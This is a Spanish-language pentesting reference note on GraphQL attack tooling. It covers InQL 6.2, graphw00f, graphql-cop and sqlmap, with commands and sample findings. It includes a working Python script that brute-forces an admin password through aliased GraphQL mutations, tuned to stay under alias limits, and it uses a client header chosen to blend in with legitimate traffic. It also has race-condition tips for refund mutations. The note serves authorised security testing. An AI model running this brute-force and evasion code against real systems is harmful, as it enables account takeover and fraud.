---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - GraphQL
  - Tipo/Arsenal
Descripción: "El arsenal real de 2026 con su estado de mantenimiento verificado: InQL 6.2 absorbe media caja de herramientas, qué sigue vivo fuera de Burp y qué lleva años muerto"
Fecha de actualización: 2026-12-29
Nota previa: "[[12 - Detección y telemetría de ataques a GraphQL]]"
Nota siguiente: "[[14 - Playbook de GraphQL]]"
Area: "[[GraphQL.base|GraphQL]]"
---

El arsenal de GraphQL que circula en guías y cheat sheets lleva años congelado, y la mitad de lo que recomienda no se actualiza desde 2022. Esta nota lo ordena por **fase**, con un comando real y la lectura de su salida para cada herramienta, y con el **estado de mantenimiento verificado contra la API de GitHub el 2026-12-23** — porque instalar un binario de hace cinco años contra el objetivo de un cliente es una forma cara de perder una tarde.

| Herramienta | Última release | Último push | Veredicto |
| - | - | - | - |
| **InQL** | **6.2.0 · 2026-12-04** | 2026-12-12 | <mark style="background: #FF5582A6;">La pieza central</mark> |
| clairvoyance | v2.5.5 · 2025-12-05 | 2025-12-05 | Viva |
| graphql-cop | 1.15 · 2025-11-07 | 2025-11-20 | Viva |
| graphw00f | 1.2.1 · 2025-04-15 | 2026-05-16 | Viva |
| GraphQL Threat Matrix | — | 2025-07-01 | Referencia, se mantiene |
| graphql-path-enum | — | 2024-08-31 | Parada, aún útil |
| **GraphQLmap** | **ninguna** | 2024-03-11 | <mark style="background: #FFB86CA6;">Evítala</mark> |
| **CrackQL** | **1.0 · 2022-07-02** | 2024-08-03 | <mark style="background: #FFB86CA6;">Muerta: usa InQL</mark> |

# La pieza central: InQL 6.2

Casi todo el material describe InQL como "una pestaña para editar queries sin pelearse con el JSON". <mark style="background: #8000E1A6;">Eso era InQL 4</mark>. La versión 6.2 absorbió las funciones de otras cuatro herramientas y es, en 2026, el punto de partida por defecto en cualquier workflow con Burp.

Lo que trae, y a qué sustituye:

| Pestaña / función | Qué hace | Sustituye a |
| - | - | - |
| **Scanner** | Genera **todas** las queries, mutations y subscriptions del esquema, con profundidad e indentación configurables. Incluye *Points of Interest* (categorías de campos sospechosos) y **detección de referencias circulares** | Scripts propios + Voyager para los ciclos |
| **Batch Queries** | Ataques por **alias o array batching** con modos estilo Intruder (*Sniper*, *Battering ram*, *Pitchfork*, *Cluster bomb*) y payloads de wordlist, fichero, rango numérico o fuerza bruta | **CrackQL** |
| **Engine Fingerprinting** | Identifica el motor del backend desde Burp | **graphw00f** |
| **Attack Vector Scanner** | Comprueba introspección, field suggestions, límites de batching, profundidad y complejidad, queries y mutations por GET, y POST con formulario | **graphql-cop** |
| **Schema Reconstruction** | Reconstruye el esquema a partir del **histórico de Burp** (*Extract Schema from History*) | Trabajo manual |
| **Schema Bruteforcer** | Recupera el esquema con introspección cerrada, *"based on Clairvoyance"* | **clairvoyance**, dentro de Burp |
| Editor nativo | Pestaña *GraphQL (InQL)* en Repeater/Proxy con resaltado del esquema | — |
| GraphiQL + Voyager | Servidores **locales** a los que mandar el esquema analizado | Las instancias públicas |

Esa última línea resuelve de paso el problema de OPSEC de [[02 - Introspección y fuga de esquema]]: <mark style="background: #FFB8EBA6;">el Voyager de InQL corre en tu máquina</mark>, así que el esquema del cliente no sale de ella.

El flujo que de verdad se usa: navegar la app con el proxy → *Extract Schema from History* o introspección desde el Scanner → *Points of Interest* para priorizar → mandar las queries generadas a Repeater y a Autorize → *Batch Queries* para lo que necesite volumen.

> [!important]+ Burp ya trae soporte nativo
> Antes de instalar nada: Burp tiene desde hace años una pestaña **GraphQL** en el Inspector de Repeater y Proxy, que separa `query` de `variables` y formatea el documento. Para editar una query a mano no hace falta extensión. InQL aporta el **esquema** (generación, reconstrucción, análisis), no el formateo.

# Fingerprint y auditoría de configuración (fuera de Burp)

## graphw00f

```shell-session
$ git clone https://github.com/dolevf/graphw00f && cd graphw00f
$ python3 main.py -d -f -t https://target
```

`-d` detecta el endpoint entre las rutas conocidas, `-f` hace el fingerprint. La salida útil es el enlace a la **GraphQL Threat Matrix** del motor detectado: ahí está, por implementación, qué defensas trae de fábrica, si soporta batching y qué CVE ha tenido.

## graphql-cop

La auditoría de configuración más rápida que existe. **Trece** comprobaciones, y <mark style="background: #ADCCFFA6;">devuelve el comando `cURL` para reproducir cada hallazgo</mark>, que es lo que hace que sus resultados se puedan meter en un informe sin reescribirlos.

Saber **exactamente** qué prueba —y qué no— evita el error de dar un objetivo por auditado. Los trece, por nombre de fichero en `lib/tests/`:

| Familia | Tests |
| - | - |
| DoS (5) | `alias_overloading`, `batch`, `circular_introspection`, `directive_overloading`, `field_duplication` |
| Fuga de información (8) | `introspect`, `field_suggestions`, `graphiql`, `trace_mode`, `unhandled_error`, `get_method_support`, `get_based_mutation`, `post_based_csrf` |

<mark style="background: #FF5582A6;">Lo que **no** cubre, y es el motivo de que no sustituya a nada</mark>: ninguna prueba de **autorización** (ni BOLA ni BFLA), ninguna de **inyección**, ningún límite de **profundidad** ni de **coste** calculado, y nada de federación (`_service`, `_entities`). Es un *baseline* de configuración de cinco minutos, no una auditoría. El `trace_mode` sí merece atención propia: detecta el tracing de Apollo activo, que expone tiempos por resolver y, con ellos, un mapa de qué campos tocan base de datos.

```shell-session
$ python3 graphql-cop.py -t https://target/graphql \
    -H '{"Authorization": "Bearer eyJ…"}' \
    -x http://127.0.0.1:8080 -o json
```

```text
[HIGH] Introspection Query Enabled (Information Leakage)
[LOW]  GraphQL Playground UI (Information Leakage)
[HIGH] Alias Overloading with 100+ aliases is allowed (Denial of Service)
[HIGH] Queries are allowed with 1000+ of the same repeated field (Denial of Service)
```

Flags que importan: `-o json` para postprocesar, `-x` para pasarlo por Burp y revisar cada petición, `-e` para excluir tests (p. ej. `-e field_duplication` si el alcance prohíbe pruebas de DoS), `-l` para listar los tests y `-f` para forzar el escaneo cuando no detecta GraphQL.

> [!warning]+ Cómo interpretar sus hallazgos de batching
> `[HIGH] Batch Queries` significa que la petición en array **no falló**, no que las N operaciones se ejecutaran. Verifícalo a mano: en Apollo con `allowBatchedHttpRequests: false` la respuesta es `Operation batching disabled` ([[07 - Abuso de coste - aliasing, batching y DoS]]). Reportar batching sin esa comprobación es un falso positivo con tu firma.

# Explotación

## Lo que ya no se usa, y con qué se sustituye

- **CrackQL** (release `1.0` de **julio de 2022**, sin commits desde agosto de 2024) se recomienda en todas partes para fuerza bruta con batching. Su función la cubre hoy la pestaña *Batch Queries* de InQL, con modos de Intruder y sin dependencias muertas.
- **GraphQLmap** (**sin ninguna release**, último push marzo de 2024) se recomienda para explotar inyecciones. Para SQLi real, el camino es guardar la petición y pasársela a `sqlmap` marcando el punto de inyección:

```shell-session
$ sqlmap -r graphql-req.txt --batch --level 3 --risk 2
```

Con el payload en el cuerpo JSON y el marcador `*` en el valor del argumento. Los matices de transporte (escapado del JSON, el comentario que se rompe) están en [[12 - SQLi en APIs, JSON y GraphQL]].

## El script de 15 líneas que vale por una herramienta

Muchísimo de lo que se hace en GraphQL es "genera un documento con N alias del mismo campo". No necesita herramienta:

```python
#!/usr/bin/env python3
import json, sys, requests

URL, FIELD = "https://target/graphql", 'login(user:"admin", password:"{}")'
payloads = [l.strip() for l in open(sys.argv[1]) if l.strip()]
BATCH = 10   # por debajo del maxAliases del objetivo

for i in range(0, len(payloads), BATCH):
    chunk = payloads[i:i + BATCH]
    body = " ".join(f'a{n}: {FIELD.format(p)} {{ success }}' for n, p in enumerate(chunk))
    r = requests.post(URL, json={"query": "mutation Login { %s }" % body},
                      headers={"apollographql-client-name": "web"})
    for n, p in enumerate(chunk):
        if (r.json().get("data") or {}).get(f"a{n}", {}).get("success"):
            print(f"[+] {p}")
```

Tres detalles lo hacen útil de verdad: el `BATCH` por debajo del `maxAliases` del objetivo (15 por defecto en `graphql-armor`), la cabecera de identidad de cliente para fundirse con el tráfico legítimo ([[12 - Detección y telemetría de ataques a GraphQL]]), y leer el resultado **por alias** en vez de por código de estado — porque el status siempre es 200.

## Turbo Intruder para carreras y volumen

Para [[00 - Fundamentos de Race Conditions (TOCTOU)|race conditions]] sobre mutations y para medir límites de rate, Turbo Intruder con `engine=Engine.BURP2` y el *single-packet attack* de HTTP/2 es la opción correcta: manda N peticiones en un solo paquete TCP y elimina el jitter de red, que es justo lo que hace falta para ganar una carrera en un `redeem`/`refund`.

# Clientes y visualización

- **GraphiQL / Altair / Apollo Sandbox** — para explorar a mano con autocompletado del esquema. Autohospedados o dentro de InQL, **nunca** los públicos con el esquema de un cliente.
- **GraphQL Voyager** — el grafo del esquema; es como se localizan los ciclos y los caminos indirectos a tipos sensibles. `docker run -p 8080:80 apisguru/graphql-voyager` o la instancia de InQL.
- **`get-graphql-schema`** — introspección → SDL en una línea: `npx get-graphql-schema https://target/graphql > schema.graphql`. El SDL en disco es grepeable, y eso vale más que cualquier interfaz.

# Escaneo y defensa

- **nuclei** con las plantillas de GraphQL detecta endpoints, introspección abierta e IDE expuestos en escaneo masivo. Útil para barrer un perímetro, no para profundizar: `nuclei -l hosts.txt -tags graphql`.
- **graphql-armor** — del lado defensivo, pero móntalo **en local** para probar tus propios bypass contra límites reales antes de asumir que funcionan contra el objetivo.
- **Escape, Inigo, Apollo GraphOS** — plataformas comerciales de seguridad GraphQL. Si el cliente usa una, los errores de bloqueo no tendrán el formato `errors[]` del motor; eso es lo que te dice que hay una capa delante.

# Flujo completo

```mermaid
flowchart LR
    A["Navegar la app<br>con el proxy"] --> B["graphw00f<br>motor + endpoint"]
    B --> C["graphql-cop<br>config baseline"]
    C --> D{"¿Introspección?"}
    D -->|Sí| E["InQL Scanner<br>(todas las operaciones)"]
    D -->|No| F["InQL Schema Bruteforcer<br>o clairvoyance"]
    E --> G["Points of Interest<br>+ referencias circulares"]
    F --> G
    G --> H["Autorize: BOLA/BFLA<br>con 3 identidades"]
    G --> I["Batch Queries:<br>rate-limit y fuerza bruta"]
    G --> J["sqlmap / manual:<br>inyección en argumentos"]
    H --> K["Informe mapeado a<br>OWASP API Top 10"]
    I --> K
    J --> K
```

Con esto se cierra el recorrido de **GraphQL**. Como API que es, comparte el corazón del [[00 - Introducción a las API Attacks|pentest de APIs]]: autorización rota, mass assignment y bypass de límites — lo que cambia es que aquí el esquema te lo cuenta todo de antemano.

## Fuentes

- Estado de mantenimiento verificado contra la API de GitHub el 2026-12-23: [InQL](https://github.com/doyensec/inql) · [clairvoyance](https://github.com/nikitastupin/clairvoyance) · [graphql-cop](https://github.com/dolevf/graphql-cop) · [graphw00f](https://github.com/dolevf/graphw00f) · [GraphQLmap](https://github.com/swisskyrepo/GraphQLmap) · [CrackQL](https://github.com/nicholasaleks/CrackQL) · [graphql-path-enum](https://gitlab.com/dee-see/graphql-path-enum)
- Los 13 tests de graphql-cop enumerados a partir del árbol real del repositorio (`lib/tests/`, API de GitHub, 2026-12-23). Funciones de InQL 6.2 y de graphql-cop 1.15 tomadas de sus `README.md` oficiales (pestañas *Scanner*, *Batch Queries*, *Engine Fingerprinting*, *Attack Vector Scanner*, *Schema Reconstruction*, *Schema Bruteforcer*; los flags de graphql-cop)
- [GraphQL Threat Matrix](https://github.com/nicholasaleks/graphql-threat-matrix) · [GraphQL Voyager](https://github.com/graphql-kit/graphql-voyager) · [GraphQL Armor](https://escape.tech/graphql-armor/)
- OWASP — [GraphQL Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html)

> [!info]+ El procedimiento completo
> El orden de uso y el criterio de elección: [[14 - Playbook de GraphQL]].
